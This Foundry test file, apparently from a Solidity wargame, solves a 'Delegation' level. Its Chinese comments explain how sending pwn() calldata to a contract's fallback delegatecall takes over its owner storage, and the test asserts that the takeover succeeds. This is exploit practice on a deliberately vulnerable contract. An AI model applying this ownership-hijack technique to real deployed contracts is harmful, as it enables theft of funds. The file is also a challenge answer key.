// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {DelegationFactory} from "../src/levels/DelegationFactory.sol";
import {Delegation} from "../src/levels/Delegation.sol";

// Level 6: Delegation
// delegatecall：借 Delegate 的 pwn() 代码，跑在 Delegation 的存储上 → 写掉 Delegation.owner
// 真实原型：2017 Parity 多签钱包事故（1.5 亿美元永久冻结）
contract Level06_Delegation_Test is Test {
    address public player = makeAddr("player");
    DelegationFactory public factory;
    Delegation public instance;

    function setUp() public {
        factory = new DelegationFactory();
        instance = Delegation(factory.createInstance(player));
        assertTrue(instance.owner() != player, "player should not start as owner");
    }

    function test_Solve() public {
        // 直接向 Delegation 发送 pwn() 的 calldata：
        // 没有 pwn() → 落入 fallback → delegatecall 给 Delegate → pwn() 在 Delegation 的存储上执行
        vm.prank(player);
        (bool ok, ) = address(instance).call(abi.encodeWithSignature("pwn()"));
        assertTrue(ok, "call failed");

        // delegatecall 保留原调用者：Delegation.owner = player
        assertEq(instance.owner(), player, "ownership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 6 not cleared"
        );
    }
}
